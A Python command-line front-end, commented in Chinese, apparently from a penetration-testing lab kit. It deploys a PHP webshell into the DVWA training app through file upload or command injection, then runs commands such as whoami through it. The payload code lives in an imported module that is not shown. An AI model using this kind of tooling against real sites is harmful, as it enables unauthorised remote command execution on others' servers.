#!/usr/bin/env python
"""DVWA webshell 投递与使用工具 —— 与另外四个工具共用同一套 cookie / 级别约定。

三条路径：文件上传模块、命令执行写文件、（手工）SQL 注入 OUTFILE。
仅用于本地授权实验环境。

用法:
    python webshell.py                              # 自动投递 + 验证 + whoami
    python webshell.py -a deploy -l medium -m upload
    python webshell.py -a run --url http://127.0.0.1/hackable/uploads/dsh.php --token DSHxxx -x whoami -x ipconfig
    python webshell.py -a delete --url ... --token DSHxxx
"""

from __future__ import annotations

import argparse
import json
import sys

from sqlitool import __version__
from sqlitool.client import DEFAULT_COOKIE, LEVELS, AuthError, TargetError
from sqlitool.console import Console
from sqlitool.webshell import (
    DEFAULT_EXEC_TARGET,
    DEFAULT_SHELL_NAME,
    DEFAULT_UPLOAD_TARGET,
    DEFAULT_WEB_ROOT,
    run_webshell,
)

DEFAULT_COMMANDS = ["whoami"]


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="webshell.py",
        description="DVWA webshell 投递与使用工具 —— 仅用于本地授权实验环境",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    parser.add_argument(
        "-a", "--action", default="deploy",
        choices=["deploy", "run", "delete", "probe"], help="动作",
    )
    parser.add_argument("-t", "--target", default=DEFAULT_UPLOAD_TARGET,
                        help="上传模块地址")
    parser.add_argument("--exec-target", default=DEFAULT_EXEC_TARGET,
                        help="命令执行模块地址（rce 路径用）")
    parser.add_argument("--web-root", default=DEFAULT_WEB_ROOT,
                        help="站点根目录绝对路径（rce 路径写文件用）")
    parser.add_argument("-c", "--cookie", default=DEFAULT_COOKIE, help="会话 cookie")
    parser.add_argument(
        "-l", "--level", default="low", choices=list(LEVELS), help="安全级别"
    )
    parser.add_argument(
        "-m", "--method", default="auto", choices=["auto", "upload", "rce"],
        help="投递方式，auto 表示先上传后写文件",
    )
    parser.add_argument("-n", "--name", default=DEFAULT_SHELL_NAME,
                        help="webshell 文件名")
    parser.add_argument("--token", default=None,
                        help="webshell 口令（默认随机生成，运行时会打印）")
    parser.add_argument("--url", default=None,
                        help="已投递 webshell 的地址（run / delete 必填）")
    parser.add_argument(
        "-x", "--cmd", action="append", default=None,
        help=f"要执行的命令，可重复（默认 {'/'.join(DEFAULT_COMMANDS)}）",
    )
    parser.add_argument("--timeout", type=float, default=20.0, help="单次请求超时")
    parser.add_argument("--json", dest="json_path", default=None, help="结果写入 JSON")
    parser.add_argument("--no-color", action="store_true", help="关闭彩色输出")
    parser.add_argument("-v", "--verbose", action="store_true", help="详细输出")
    parser.add_argument("--version", action="version", version=f"%(prog)s {__version__}")
    return parser


def _print_report(entry: dict, console: Console) -> None:
    console.section("结果")
    rows = [
        ("动作", entry.get("action") or "-"),
        ("级别", entry.get("level") or "-"),
        ("投递路径", entry.get("path") or "-"),
        ("地址", entry.get("url") or "-"),
        ("口令", f"k={entry.get('token')}" if entry.get("token") else "-"),
        ("成功", "是" if entry.get("ok") else "否"),
        ("请求数", str(entry.get("requests", 0))),
        ("耗时", f"{entry.get('elapsed', 0)}s"),
    ]
    for label, value in rows:
        console.kv(label, value)

    for item in entry.get("outputs") or []:
        console.write(console.paint(f"$ {item['cmd']}", "cyan"))
        for line in (item.get("output") or "(空)").splitlines():
            console.write("  " + line)

    if entry.get("message"):
        console.warn(entry["message"])
    if entry.get("error"):
        console.err(entry["error"])


def main(argv: list[str] | None = None) -> int:
    args = build_parser().parse_args(argv)
    console = Console(color=False if args.no_color else None, verbose=args.verbose)

    console.write(console.paint("  WEBSHELL  //  DVWA 落地与使用", "bold", "magenta"))
    console.write(console.paint(f"  v{__version__}  |  仅用于本地授权测试环境 (DVWA)", "grey"))
    console.write()

    if args.action == "run" and not args.cmd:
        args.cmd = list(DEFAULT_COMMANDS)

    if args.level == "high" and args.action == "deploy":
        console.warn("high 级别：上传被扩展名白名单挡、RCE 过滤 ( ) $ -，两条自动路径都会失败")
        console.info("请参考 README 15.5 的 SQL 注入 OUTFILE 手工路径")

    code = 0
    entry: dict = {}
    try:
        entry = run_webshell(args, console)
    except AuthError as exc:
        console.err(f"登录态问题: {exc}")
        console.info("处理办法：浏览器重新登录 DVWA 后复制新的 PHPSESSID，用 -c 传入")
        code = 2
    except TargetError as exc:
        console.err(f"请求失败: {exc}")
        console.info("处理办法：确认 phpstudy 的 Apache 已启动，且目标地址可访问")
        code = 3

    if entry:
        _print_report(entry, console)

    if args.json_path and entry:
        try:
            with open(args.json_path, "w", encoding="utf-8") as handle:
                json.dump(entry, handle, ensure_ascii=False, indent=2)
            console.info(f"结果已写入 {args.json_path}")
        except OSError as exc:
            console.err(f"写入结果失败: {exc}")
            code = code or 4

    if code:
        return code
    if not entry:
        return 1
    return 0 if entry.get("ok") else 1


if __name__ == "__main__":
    sys.exit(main())
